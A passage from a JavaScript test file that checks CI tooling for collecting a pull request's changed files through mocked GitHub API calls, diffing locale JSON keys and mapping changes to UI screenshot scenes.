const mockGhSyncBehind = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    return JSON.stringify({ status: 'behind', files: [] });
  }
  return '';
};
const syncBehindPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncBehind,
});
check(
  'synchronize with behind compare triggers all scenes',
  mapPathsToScenes(syncBehindPaths),
  ALL_SCENES,
);

// Scenario G: synchronize push where compare succeeds with 0 file changes
const mockGhSyncEmptyCompare = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    return JSON.stringify({ status: 'identical', files: [] });
  }
  if (url.startsWith('repos/owner/repo/pulls/123/files')) {
    // Should NOT be called
    return JSON.stringify([{ filename: 'src/components/GistView.tsx' }]);
  }
  return '';
};
const syncEmptyPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncEmptyCompare,
});
check('synchronize with empty compare yields empty files without fallback', syncEmptyPaths, []);
check('synchronize with empty compare yields no UI scenes', mapPathsToScenes(syncEmptyPaths), []);

// Scenario E: synchronize push where compare list is truncated (>= 300 files)
const mockGhSyncTruncated = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    const dummyFiles = Array.from({ length: 300 }, (_, i) => ({ filename: `file${i}.ts` }));
    return JSON.stringify({ status: 'ahead', files: dummyFiles });
  }
  return '';
};
const syncTruncatedPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncTruncated,
});
check(
  'synchronize with truncated compare triggers all scenes',
  mapPathsToScenes(syncTruncatedPaths),
  ALL_SCENES,
);

// Scenario F: synchronize push where compare fails completely, falls back directly to PR files
const mockGhSyncCompareFails = (args) => {
  const url = args[1];
  if (url.startsWith(`repos/owner/repo/compare/${beforeSha}...${headSha}`)) {
    throw new Error('compare endpoint error');
  }
  if (url.startsWith('repos/owner/repo/pulls/123/files')) {
    return JSON.stringify([{ filename: 'src/components/GistView.tsx' }]);
  }
  return '';
};
const syncFallbackPaths = collectChangedPaths({
  repo: 'owner/repo',
  pr: 123,
  action: 'synchronize',
  beforeSha,
  headSha,
  executor: mockGhSyncCompareFails,
});
check('synchronize falling back to PR files on compare failure', syncFallbackPaths, [
  'src/components/GistView.tsx',
]);
check('synchronize fallback to PR files maps to gist scene', mapPathsToScenes(syncFallbackPaths), [
  'gists',
]);

// 15. diffLocaleKeys — key-level diffing over the contents API
const baseAppJson = JSON.stringify({
  settingsPanel: { general: '通用' },
  pluginSettingsPanel: { 'customize-icon': '自定义图标' },
  header: { settings: '设置' },
});
const headAppJson = JSON.stringify({
  settingsPanel: { general: '通用' },
  pluginSettingsPanel: { 'customize-icon': '自定义图标', 'reset-icon': '恢复默认图标' },
  header: { settings: '设置' },
});
const baseGistsJson = JSON.stringify({ gistView: { title: 'Gist' } });
const headGistsJson = baseGistsJson;

const mockContentExecutor = (args) => {
  const url = args[1];
  const ref = decodeURIComponent((url.match(/[?&]ref=([^&]+)$/) ?? [])[1] ?? '');
  if (url.includes('src/locales/zh/app.json')) {
    return ref === beforeSha ? baseAppJson : headAppJson;
  }
  if (url.includes('src/locales/zh/gists.json')) {
    return ref === beforeSha ? baseGistsJson : headGistsJson;
  }
  throw new Error(`unexpected api call: ${url}`);
};

const localeKeys = await diffLocaleKeys({
  repo: 'owner/repo',
  paths: ['src/locales/zh/app.json', 'src/locales/zh/gists.json'],
  baseRef: beforeSha,
  headRef: headSha,
  executor: mockContentExecutor,
});
check('locale key diff returns changed keys per file', localeKeys, {
  'src/locales/zh/app.json': ['pluginSettingsPanel'],
  'src/locales/zh/gists.json': [],
});
check(
  'locale key diff integrates with scene mapping',
  mapPathsToScenes(['src/locales/zh/app.json', 'src/locales/zh/gists.json'], localeKeys),
  [
    'settings-plugins',
    'settings-plugins-icon-picker',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
  ],
);

const mockFailingContentExecutor = (args) => {
  const url = args[1];
  const ref = decodeURIComponent((url.match(/[?&]ref=([^&]+)$/) ?? [])[1] ?? '');
  if (url.includes('gists.json')) throw new Error('contents api down');
  return ref === beforeSha ? baseAppJson : headAppJson;
};
const partialKeys = await diffLocaleKeys({
  repo: 'owner/repo',
  paths: ['src/locales/zh/app.json', 'src/locales/zh/gists.json'],
  baseRef: beforeSha,
  headRef: headSha,
  executor: mockFailingContentExecutor,
});
check('unreadable locale files are omitted for file-level fallback', Object.keys(partialKeys), [
  'src/locales/zh/app.json',
]);
check(
  'omitted locale files fall back conservatively in scene mapping',
  mapPathsToScenes(['src/locales/zh/app.json', 'src/locales/zh/gists.json'], partialKeys),
  [
    'gists',
    'settings-plugins',
    'settings-plugins-icon-picker',
    'settings-plugins-marketplace',
    'settings-plugins-sources',
  ],
);

// 16. PR 579 simulation: auto-update settings only
check(
  'PR 579 app.json updateChecker key maps to settings-general',
  classifyLocaleKeys('app', ['updateChecker']),
  ['settings-general'],
);
check(
  'PR 579 app.json updateNotificationBanner key is deferred',
  classifyLocaleKeys('app', ['updateNotificationBanner']),
  ['deferred'],
);
check(
  'PR 579 full diff maps to exactly the visible pages',
  mapPathsToScenes(
    [
      'src/components/UpdateChecker.test.tsx',
      'src/components/UpdateChecker.tsx',
      'src/components/settings/AppearancePanel.test.tsx',
      'src/components/settings/GeneralPanel.tsx',
      'src/hooks/useAutoUpdateCheck.test.ts',
      'src/hooks/useAutoUpdateCheck.ts',
      'src/locales/de/app.json',
      'src/locales/en/app.json',
      'src/locales/zh/app.json',
      'src/store/initialState.ts',
      'src/store/schema.ts',
      'src/store/slices/preferenceSlice.ts',
      'src/store/types.ts',
      'src/types/index.ts',
    ],
    {
      'src/locales/de/app.json': ['updateChecker', 'generalPanel'],
      'src/locales/en/app.json': ['updateChecker', 'generalPanel'],
      'src/locales/zh/app.json': ['updateChecker', 'generalPanel'],
    },
  ),
  ['settings-general', 'settings-appearance'],
);

check(
  'PR 579 update-dialog-only change stays conservative',
  mapPathsToScenes(['src/components/UpdateChecker.tsx']),
  ALL_SCENES,
);

// 17. Diff-scoped precision rules: modal-only, header-only, sub-page-only
check(
  'modal-only component diff emits only its modal variant without base view or dark theme',
  mapPathsToScenes(['src/components/RepositoryEditModal.tsx']),
  ['repositories-edit-modal'],
);

check(
  'add-account modal-only diff emits only its modal variant',
  mapPathsToScenes(['src/components/AddAccountModal.tsx']),
  ['repositories-add-account-modal'],
);

check(
  'external discovery feeds modal-only diff emits only its modal variant',
  mapPathsToScenes(['src/components/ExternalDiscoveryFeedsModal.tsx']),
  ['discovery-external-feeds-modal'],
);

check(
  'settings modal-only component diff emits only its modal variant without base tab',
  mapPathsToScenes(['src/components/settings/PluginIconPickerDialog.tsx']),
  ['settings-plugins-icon-picker'],
);

check(
  'modal-only locale key diff emits only its modal variant',
  mapPathsToScenes(['src/locales/zh/app.json'], {
    'src/locales/zh/app.json': ['repositoryEditModal'],
  }),
  ['repositories-edit-modal'],
);

check(
  'modal component paired with base component emits both base and modal variant',
  mapPathsToScenes(['src/components/RepositoryCard.tsx', 'src/components/RepositoryEditModal.tsx']),
  ['repositories-light', 'repositories-dark', 'repositories-edit-modal'],
);

check(
  'modal component paired with deferred state slice emits only modal variant',
  mapPathsToScenes(['src/store/slices/preferenceSlice.ts', 'src/components/GistDetailModal.tsx']),
  ['gists-gist-detail'],
);

check(
  'header + workspace page header diff emits only repositories-light',
  mapPathsToScenes(['src/components/Header.tsx', 'src/components/WorkspacePageHeader.tsx']),
  ['repositories-light'],
);

check(
  'nested settings sub-panel diff emits only its specific settings tab scene',
  mapPathsToScenes([
    'src/components/settings/data-management/CacheCleanupSubPanel.tsx',
    'src/components/settings/data-management/FeedStorageSubPanel.tsx',
  ]),
  ['settings-data'],
);

check(
  'single settings sub-tab panel diff emits only that tab without multi-theme expansion',
  mapPathsToScenes(['src/components/settings/McpSettingsPanel.tsx']),
  ['settings-mcp'],
);

console.log(`\nTest result: ${failures === 0 ? 'ALL PASSED' : `${failures} FAILURE(S)`}`);
process.exit(failures ? 1 : 0);
